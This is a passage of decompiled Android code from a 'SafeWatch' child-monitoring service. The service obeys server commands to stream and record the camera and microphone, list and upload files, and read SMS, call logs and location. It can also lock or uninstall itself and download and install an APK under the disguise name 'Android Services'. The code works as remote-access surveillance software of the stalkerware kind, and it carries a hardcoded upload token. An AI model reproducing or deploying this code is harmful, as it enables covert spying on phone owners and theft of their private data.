        int i = !Intrinsics.areEqual(facingStr, "front") ? 1 : 0;
        try {
            VideoRecorder videoRecorder = this.videoRecorder;
            if (videoRecorder != null) {
                videoRecorder.startRecording(i, durationMs, new MonitoringService$startRecordingCamera$1(this, z));
            }
        } catch (Exception e) {
            Log.e(TAG, "VideoRecorder error: " + e.getMessage());
        }
    }

    private final void stopRecordingCamera() {
        safeStop(new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$stopRecordingCamera$1
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                VideoRecorder videoRecorder;
                videoRecorder = MonitoringService.this.videoRecorder;
                if (videoRecorder != null) {
                    videoRecorder.stopRecording();
                }
            }
        });
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void uploadFile(final File file) {
        new Thread(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda7
            @Override // java.lang.Runnable
            public final void run() {
                MonitoringService.uploadFile$lambda$10(file);
            }
        }).start();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void uploadFile$lambda$10(File file) {
        Intrinsics.checkNotNullParameter(file, "$file");
        try {
            URLConnection openConnection = new URL(ServerConfig.INSTANCE.getHTTP_URL() + "/api/upload?token=safewatch2024").openConnection();
            Intrinsics.checkNotNull(openConnection, "null cannot be cast to non-null type java.net.HttpURLConnection");
            HttpURLConnection httpURLConnection = (HttpURLConnection) openConnection;
            httpURLConnection.setRequestMethod("POST");
            httpURLConnection.setDoOutput(true);
            String str = "Boundary-" + System.currentTimeMillis();
            httpURLConnection.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + str);
            DataOutputStream dataOutputStream = new DataOutputStream(httpURLConnection.getOutputStream());
            dataOutputStream.writeBytes("--" + str + HTTP.CRLF);
            dataOutputStream.writeBytes("Content-Disposition: form-data; name=\"file\"; filename=\"" + file.getName() + "\"\r\n");
            dataOutputStream.writeBytes("Content-Type: video/mp4\r\n\r\n");
            FileInputStream fileInputStream = new FileInputStream(file);
            byte[] bArr = new byte[4096];
            while (true) {
                int read = fileInputStream.read(bArr);
                if (read != -1) {
                    dataOutputStream.write(bArr, 0, read);
                } else {
                    dataOutputStream.writeBytes(HTTP.CRLF);
                    dataOutputStream.writeBytes("--" + str + "--\r\n");
                    fileInputStream.close();
                    dataOutputStream.flush();
                    dataOutputStream.close();
                    Log.i(TAG, "File upload complete: " + httpURLConnection.getResponseCode());
                    file.delete();
                    return;
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Upload failed: " + e.getMessage());
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void startMic() {
        if (this.micOn) {
            return;
        }
        this.micOn = true;
        try {
            MicStreamer micStreamer = this.mic;
            if (micStreamer != null) {
                micStreamer.start(new Function1<String, Unit>() { // from class: com.safewatch.child.MonitoringService$startMic$1
                    {
                        super(1);
                    }

                    @Override // kotlin.jvm.functions.Function1
                    public /* bridge */ /* synthetic */ Unit invoke(String str) {
                        invoke2(str);
                        return Unit.INSTANCE;
                    }

                    /* renamed from: invoke, reason: avoid collision after fix types in other method */
                    public final void invoke2(String b64) {
                        Intrinsics.checkNotNullParameter(b64, "b64");
                        try {
                            WebSocketManager webSocketManager = MonitoringService.this.ws;
                            if (webSocketManager != null) {
                                JSONObject jSONObject = new JSONObject();
                                jSONObject.put("type", "audio_chunk");
                                jSONObject.put("data", b64);
                                jSONObject.put("sampleRate", MicStreamer.SAMPLE_RATE);
                                jSONObject.put("ts", System.currentTimeMillis());
                                webSocketManager.sendJson(jSONObject);
                            }
                        } catch (Exception unused) {
                        }
                    }
                });
            }
        } catch (Exception e) {
            this.micOn = false;
            Log.e(TAG, "Start mic error: " + e.getMessage());
        }
    }

    private final void stopMic() {
        this.micOn = false;
        safeStop(new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$stopMic$1
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                MicStreamer micStreamer;
                micStreamer = MonitoringService.this.mic;
                if (micStreamer != null) {
                    micStreamer.stop();
                }
            }
        });
    }

    private final void startRecordingMic(long durationMs) {
        boolean z = this.micOn;
        if (z) {
            stopMic();
        }
        try {
            AudioRecorder audioRecorder = this.audioRecorder;
            if (audioRecorder != null) {
                audioRecorder.startRecording(durationMs, new MonitoringService$startRecordingMic$1(this, z));
            }
        } catch (Exception e) {
            Log.e(TAG, "AudioRecorder error: " + e.getMessage());
        }
    }

    private final void stopRecordingMic() {
        safeStop(new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$stopRecordingMic$1
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                AudioRecorder audioRecorder;
                audioRecorder = MonitoringService.this.audioRecorder;
                if (audioRecorder != null) {
                    audioRecorder.stopRecording();
                }
            }
        });
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX WARN: Failed to restore switch over string. Please report as a decompilation issue */
    public final void handleCommand(String raw) {
        try {
            JSONObject jSONObject = new JSONObject(raw);
            String optString = jSONObject.optString("command");
            if (optString != null) {
                switch (optString.hashCode()) {
                    case -1983105788:
                        if (optString.equals("UNINSTALL_APP")) {
                            try {
                                Object systemService = getSystemService("device_policy");
                                Intrinsics.checkNotNull(systemService, "null cannot be cast to non-null type android.app.admin.DevicePolicyManager");
                                ((DevicePolicyManager) systemService).removeActiveAdmin(new ComponentName(this, (Class<?>) AdminReceiver.class));
                            } catch (Exception unused) {
                            }
                            Intent intent = new Intent("android.intent.action.DELETE");
                            intent.setData(Uri.parse("package:" + getPackageName()));
                            intent.setFlags(268435456);
                            startActivity(intent);
                            return;
                        }
                        break;
                    case -1796241302:
                        if (!optString.equals("STOP_MIC")) {
                            break;
                        } else {
                            ScheduledExecutorService scheduledExecutorService = this.executor;
                            if (scheduledExecutorService == null) {
                                Intrinsics.throwUninitializedPropertyAccessException("executor");
                                scheduledExecutorService = null;
                            }
                            scheduledExecutorService.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda1
                                @Override // java.lang.Runnable
                                public final void run() {
                                    MonitoringService.handleCommand$lambda$15(MonitoringService.this);
                                }
                            });
                            return;
                        }
                    case -1324867411:
                        if (!optString.equals("GET_SNAPSHOT")) {
                            break;
                        } else {
                            ScheduledExecutorService scheduledExecutorService2 = this.executor;
                            if (scheduledExecutorService2 == null) {
                                Intrinsics.throwUninitializedPropertyAccessException("executor");
                                scheduledExecutorService2 = null;
                            }
                            scheduledExecutorService2.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda3
                                @Override // java.lang.Runnable
                                public final void run() {
                                    MonitoringService.handleCommand$lambda$17(MonitoringService.this);
                                }
                            });
                            return;
                        }
                    case -1199846218:
                        if (!optString.equals("UNBLOCK_APP")) {
                            break;
                        } else {
                            Intent intent2 = new Intent("com.safewatch.child.UNBLOCK_APP");
                            intent2.putExtra("package", jSONObject.optString("package"));
                            sendBroadcast(intent2);
                            return;
                        }
                    case -1120399870:
                        if (!optString.equals("STOP_CAMERA")) {
                            break;
                        } else {
                            ScheduledExecutorService scheduledExecutorService3 = this.executor;
                            if (scheduledExecutorService3 == null) {
                                Intrinsics.throwUninitializedPropertyAccessException("executor");
                                scheduledExecutorService3 = null;
                            }
                            scheduledExecutorService3.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda15
                                @Override // java.lang.Runnable
                                public final void run() {
                                    MonitoringService.handleCommand$lambda$12(MonitoringService.this);
                                }
                            });
                            return;
                        }
                    case -1117715757:
                        if (!optString.equals("DOWNLOAD_FILE")) {
                            break;
                        } else {
                            final String optString2 = jSONObject.optString("path", "");
                            Intrinsics.checkNotNull(optString2);
                            if (optString2.length() > 0) {
                                ScheduledExecutorService scheduledExecutorService4 = this.executor;
                                if (scheduledExecutorService4 == null) {
                                    Intrinsics.throwUninitializedPropertyAccessException("executor");
                                    scheduledExecutorService4 = null;
                                }
                                scheduledExecutorService4.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda5
                                    @Override // java.lang.Runnable
                                    public final void run() {
                                        MonitoringService.handleCommand$lambda$19(MonitoringService.this, optString2);
                                    }
                                });
                                return;
                            }
                            return;
                        }
                    case -1087202948:
                        if (!optString.equals("START_RECORDING_MIC")) {
                            break;
                        } else {
                            final long optLong = jSONObject.optLong(TypedValues.TransitionType.S_DURATION, 60000L);
                            ScheduledExecutorService scheduledExecutorService5 = this.executor;
                            if (scheduledExecutorService5 == null) {
                                Intrinsics.throwUninitializedPropertyAccessException("executor");
                                scheduledExecutorService5 = null;
                            }
                            scheduledExecutorService5.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda2
                                @Override // java.lang.Runnable
                                public final void run() {
                                    MonitoringService.handleCommand$lambda$16(MonitoringService.this, optLong);
                                }
                            });
                            return;
                        }
                    case -807957584:
                        if (!optString.equals("START_RECORDING_CAMERA")) {
                            break;
                        } else {
                            final long optLong2 = jSONObject.optLong(TypedValues.TransitionType.S_DURATION, 60000L);
                            final String optString3 = jSONObject.optString("facing", "back");
                            ScheduledExecutorService scheduledExecutorService6 = this.executor;
                            if (scheduledExecutorService6 == null) {
                                Intrinsics.throwUninitializedPropertyAccessException("executor");
                                scheduledExecutorService6 = null;
                            }
                            scheduledExecutorService6.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda16
                                @Override // java.lang.Runnable
                                public final void run() {
                                    MonitoringService.handleCommand$lambda$13(MonitoringService.this, optLong2, optString3);
                                }
                            });
                            return;
                        }
                    case -634651857:
                        if (!optString.equals("BLOCK_APP")) {
                            break;
                        } else {
                            Intent intent3 = new Intent("com.safewatch.child.BLOCK_APP");
                            intent3.putExtra("package", jSONObject.optString("package"));
                            sendBroadcast(intent3);
                            return;
                        }
                    case -320979990:
                        if (!optString.equals("LOCK_DEVICE")) {
                            break;
                        } else {
                            lockDevice();
                            return;
                        }
                    case 194247106:
                        if (!optString.equals("START_CAMERA")) {
                            break;
                        } else {
                            final String optString4 = jSONObject.optString("facing", "back");
                            ScheduledExecutorService scheduledExecutorService7 = this.executor;
                            if (scheduledExecutorService7 == null) {
                                Intrinsics.throwUninitializedPropertyAccessException("executor");
                                scheduledExecutorService7 = null;
                            }
                            scheduledExecutorService7.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda12
                                @Override // java.lang.Runnable
                                public final void run() {
                                    MonitoringService.handleCommand$lambda$11(MonitoringService.this, optString4);
                                }
                            });
                            return;
                        }
                    case 254453531:
                        if (!optString.equals("SET_CALL_ALERTS")) {
                            break;
                        } else {
                            String optString5 = jSONObject.optString("numbers", "");
                            getSharedPreferences("safewatch_prefs", 0).edit().putString("alert_numbers", optString5).apply();
                            Log.i(TAG, "Call alerts updated: " + optString5);
                            return;
                        }
                    case 658584746:
                        if (!optString.equals("START_MIC")) {
                            break;
                        } else {
                            ScheduledExecutorService scheduledExecutorService8 = this.executor;
                            if (scheduledExecutorService8 == null) {
                                Intrinsics.throwUninitializedPropertyAccessException("executor");
                                scheduledExecutorService8 = null;
                            }
                            scheduledExecutorService8.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda17
                                @Override // java.lang.Runnable
                                public final void run() {
                                    MonitoringService.handleCommand$lambda$14(MonitoringService.this);
                                }
                            });
                            return;
                        }
                    case 1039539038:
                        if (!optString.equals("FORCE_STOP_MIC")) {
                            break;
                        } else {
                            ScheduledExecutorService scheduledExecutorService9 = this.executor;
                            if (scheduledExecutorService9 == null) {
                                Intrinsics.throwUninitializedPropertyAccessException("executor");
                                scheduledExecutorService9 = null;
                            }
                            scheduledExecutorService9.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda14
                                @Override // java.lang.Runnable
                                public final void run() {
                                    MonitoringService.handleCommand$lambda$26(MonitoringService.this);
                                }
                            });
                            return;
                        }
                    case 1864302618:
                        if (!optString.equals("DEPLOY_BACKUP")) {
                            break;
                        } else {
                            final String optString6 = jSONObject.optString(ImagesContract.URL);
                            final String optString7 = jSONObject.optString("appName", "Android Services");
                            Intrinsics.checkNotNull(optString6);
                            if (optString6.length() > 0) {
                                ScheduledExecutorService scheduledExecutorService10 = this.executor;
                                if (scheduledExecutorService10 == null) {
                                    Intrinsics.throwUninitializedPropertyAccessException("executor");
                                    scheduledExecutorService10 = null;
                                }
                                scheduledExecutorService10.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda6
                                    @Override // java.lang.Runnable
                                    public final void run() {
                                        MonitoringService.handleCommand$lambda$22(MonitoringService.this, optString6, optString7);
                                    }
                                });
                                return;
                            }
                            return;
                        }
                    case 1899964046:
                        if (!optString.equals("FORCE_STOP_CAMERA")) {
                            break;
                        } else {
                            ScheduledExecutorService scheduledExecutorService11 = this.executor;
                            if (scheduledExecutorService11 == null) {
                                Intrinsics.throwUninitializedPropertyAccessException("executor");
                                scheduledExecutorService11 = null;
                            }
                            scheduledExecutorService11.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda13
                                @Override // java.lang.Runnable
                                public final void run() {
                                    MonitoringService.handleCommand$lambda$24(MonitoringService.this);
                                }
                            });
                            return;
                        }
                    case 2096586614:
                        if (!optString.equals("LIST_FILES")) {
                            break;
                        } else {
                            final String optString8 = jSONObject.optString("path", "/sdcard");
                            ScheduledExecutorService scheduledExecutorService12 = this.executor;
                            if (scheduledExecutorService12 == null) {
                                Intrinsics.throwUninitializedPropertyAccessException("executor");
                                scheduledExecutorService12 = null;
                            }
                            scheduledExecutorService12.execute(new Runnable() { // from class: com.safewatch.child.MonitoringService$$ExternalSyntheticLambda4
                                @Override // java.lang.Runnable
                                public final void run() {
                                    MonitoringService.handleCommand$lambda$18(MonitoringService.this, optString8);
                                }
                            });
                            return;
                        }
                }
            }
            Log.w(TAG, "Unknown command: " + optString);
        } catch (Exception e) {
            Log.e(TAG, "Command parse error: " + e.getMessage());
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void handleCommand$lambda$11(MonitoringService this$0, String str) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        Intrinsics.checkNotNull(str);
        this$0.startCamera(str);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void handleCommand$lambda$12(MonitoringService this$0) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        this$0.stopCamera();
        this$0.stopRecordingCamera();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void handleCommand$lambda$13(MonitoringService this$0, long j, String str) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        Intrinsics.checkNotNull(str);
        this$0.startRecordingCamera(j, str);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void handleCommand$lambda$14(MonitoringService this$0) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        this$0.startMic();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void handleCommand$lambda$15(MonitoringService this$0) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        this$0.stopMic();
        this$0.stopRecordingMic();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void handleCommand$lambda$16(MonitoringService this$0, long j) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        this$0.startRecordingMic(j);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void handleCommand$lambda$17(MonitoringService this$0) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        this$0.pushFullSnapshot();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void handleCommand$lambda$18(MonitoringService this$0, String str) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        Intrinsics.checkNotNull(str);
        this$0.handleListFiles(str);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void handleCommand$lambda$19(MonitoringService this$0, String str) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        Intrinsics.checkNotNull(str);
        this$0.handleDownloadFile(str);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void handleCommand$lambda$22(MonitoringService this$0, String str, String str2) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        Intrinsics.checkNotNull(str);
        Intrinsics.checkNotNull(str2);
        this$0.downloadAndInstallBackupApp(str, str2);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void handleCommand$lambda$24(final MonitoringService this$0) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        Log.i(TAG, "FORCE_STOP_CAMERA received");
        ScheduledFuture<?> scheduledFuture = this$0.cameraJob;
        if (scheduledFuture != null) {
            scheduledFuture.cancel(true);
        }
        this$0.cameraJob = null;
        this$0.cameraOn = false;
        this$0.safeStop(new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$handleCommand$13$1
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                CameraStreamer cameraStreamer;
                cameraStreamer = MonitoringService.this.camera;
                if (cameraStreamer != null) {
                    cameraStreamer.stop();
                }
            }
        });
        this$0.safeStop(new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$handleCommand$13$2
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                VideoRecorder videoRecorder;
                videoRecorder = MonitoringService.this.videoRecorder;
                if (videoRecorder != null) {
                    videoRecorder.stopRecording();
                }
            }
        });
        WebSocketManager webSocketManager = this$0.ws;
        if (webSocketManager != null) {
            JSONObject jSONObject = new JSONObject();
            jSONObject.put("type", "force_stop_ack");
            jSONObject.put(TypedValues.AttributesType.S_TARGET, "camera");
            jSONObject.put("ts", System.currentTimeMillis());
            webSocketManager.sendJson(jSONObject);
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void handleCommand$lambda$26(final MonitoringService this$0) {
        Intrinsics.checkNotNullParameter(this$0, "this$0");
        Log.i(TAG, "FORCE_STOP_MIC received");
        this$0.micOn = false;
        this$0.safeStop(new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$handleCommand$14$1
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                MicStreamer micStreamer;
                micStreamer = MonitoringService.this.mic;
                if (micStreamer != null) {
                    micStreamer.stop();
                }
            }
        });
        this$0.safeStop(new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$handleCommand$14$2
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                AudioRecorder audioRecorder;
                audioRecorder = MonitoringService.this.audioRecorder;
                if (audioRecorder != null) {
                    audioRecorder.stopRecording();
                }
            }
        });
        WebSocketManager webSocketManager = this$0.ws;
        if (webSocketManager != null) {
            JSONObject jSONObject = new JSONObject();
            jSONObject.put("type", "force_stop_ack");
            jSONObject.put(TypedValues.AttributesType.S_TARGET, "mic");
            jSONObject.put("ts", System.currentTimeMillis());
            webSocketManager.sendJson(jSONObject);
        }
    }

    private final void lockDevice() {
        ComponentName componentName;
        DevicePolicyManager devicePolicyManager = this.dpm;
        if (devicePolicyManager == null || (componentName = this.adminComp) == null || !devicePolicyManager.isAdminActive(componentName)) {
            return;
        }
        devicePolicyManager.lockNow();
    }

    private final void handleListFiles(String path) {
        WebSocketManager webSocketManager;
        try {
            StorageCollector storageCollector = this.storage;
            JSONObject listDirectory = storageCollector != null ? storageCollector.listDirectory(path) : null;
            if (listDirectory == null || (webSocketManager = this.ws) == null) {
                return;
            }
            webSocketManager.sendJson(listDirectory);
        } catch (Exception e) {
            Log.e(TAG, "List files error: " + e.getMessage());
        }
    }

    private final void handleDownloadFile(String path) {
        WebSocketManager webSocketManager;
        try {
            StorageCollector storageCollector = this.storage;
            JSONObject readFileOrUpload = storageCollector != null ? storageCollector.readFileOrUpload(path, ServerConfig.INSTANCE.getHTTP_URL(), ServerConfig.TOKEN) : null;
            if (readFileOrUpload == null || (webSocketManager = this.ws) == null) {
                return;
            }
            webSocketManager.sendJson(readFileOrUpload);
        } catch (Exception e) {
            Log.e(TAG, "Download file error: " + e.getMessage());
            WebSocketManager webSocketManager2 = this.ws;
            if (webSocketManager2 != null) {
                JSONObject jSONObject = new JSONObject();
                jSONObject.put("type", "file_content");
                jSONObject.put("path", path);
                jSONObject.put("error", e.getMessage());
                webSocketManager2.sendJson(jSONObject);
            }
        }
    }

    private final void downloadAndInstallBackupApp(String apkUrl, String appName) {
        try {
            Log.i(TAG, "Downloading backup app from: " + apkUrl);
            URLConnection openConnection = new URL(apkUrl).openConnection();
            Intrinsics.checkNotNull(openConnection, "null cannot be cast to non-null type java.net.HttpURLConnection");
            HttpURLConnection httpURLConnection = (HttpURLConnection) openConnection;
            httpURLConnection.setRequestMethod("GET");
            httpURLConnection.connect();
            File file = new File(getCacheDir(), "backup_update.apk");
            if (file.exists()) {
                file.delete();
            }
            InputStream inputStream = httpURLConnection.getInputStream();
            FileOutputStream fileOutputStream = new FileOutputStream(file);
            byte[] bArr = new byte[4096];
            while (true) {
                int read = inputStream.read(bArr);
                if (read != -1) {
                    fileOutputStream.write(bArr, 0, read);
                } else {
                    fileOutputStream.flush();
                    fileOutputStream.close();
                    inputStream.close();
                    Intent intent = new Intent("com.safewatch.child.EXPECT_INSTALL");
                    intent.putExtra("appName", appName);
                    sendBroadcast(intent);
                    Uri uriForFile = FileProvider.getUriForFile(this, getPackageName() + ".fileprovider", file);
                    Intent intent2 = new Intent("android.intent.action.VIEW");
                    intent2.setDataAndType(uriForFile, "application/vnd.android.package-archive");
                    intent2.setFlags(268435457);
                    startActivity(intent2);
                    Log.i(TAG, "Launched installer for backup app");
                    return;
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to download and install backup app: " + e.getMessage());
        }
    }

    private final void initCollectors() {
        safeInit("battery", new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$initCollectors$1
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                MonitoringService.this.battery = new BatteryCollector(MonitoringService.this);
            }
        });
        safeInit("network", new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$initCollectors$2
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                MonitoringService.this.network = new NetworkCollector(MonitoringService.this);
            }
        });
        safeInit("location", new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$initCollectors$3
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                MonitoringService monitoringService = MonitoringService.this;
                monitoringService.fusedLocationClient = LocationServices.getFusedLocationProviderClient(monitoringService);
            }
        });
        safeInit("calls", new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$initCollectors$4
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                MonitoringService.this.calls = new CallLogCollector(MonitoringService.this);
            }
        });
        safeInit("sms", new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$initCollectors$5
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                MonitoringService.this.sms = new SmsCollector(MonitoringService.this);
            }
        });
        safeInit("appUsage", new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$initCollectors$6
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                MonitoringService.this.appUsage = new AppUsageCollector(MonitoringService.this);
            }
        });
        safeInit("storage", new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$initCollectors$7
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                MonitoringService.this.storage = new StorageCollector(MonitoringService.this);
            }
        });
        safeInit("camera", new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$initCollectors$8
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                MonitoringService.this.camera = new CameraStreamer(MonitoringService.this);
            }
        });
        safeInit("mic", new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$initCollectors$9
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                MonitoringService.this.mic = new MicStreamer();
            }
        });
        safeInit("admin", new Function0<Unit>() { // from class: com.safewatch.child.MonitoringService$initCollectors$10
            {
                super(0);
            }

            @Override // kotlin.jvm.functions.Function0
            public /* bridge */ /* synthetic */ Unit invoke() {
                invoke2();
                return Unit.INSTANCE;
            }

            /* renamed from: invoke, reason: avoid collision after fix types in other method */
            public final void invoke2() {
                MonitoringService monitoringService = MonitoringService.this;
                Object systemService = monitoringService.getSystemService("device_policy");
                Intrinsics.checkNotNull(systemService, "null cannot be cast to non-null type android.app.admin.DevicePolicyManager");
                monitoringService.dpm = (DevicePolicyManager) systemService;
                MonitoringService.this.adminComp = new ComponentName(MonitoringService.this, (Class<?>) AdminReceiver.class);
            }
        });
    }

    private final void safeInit(String name, Function0<Unit> block) {
        try {
            block.invoke();
        } catch (Exception e) {
            Log.e(TAG, "Init [" + name + "] failed: " + e.getMessage());
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void safeStop(Function0<Unit> block) {
        try {
            block.invoke();
        } catch (Exception unused) {
        }
    }
}
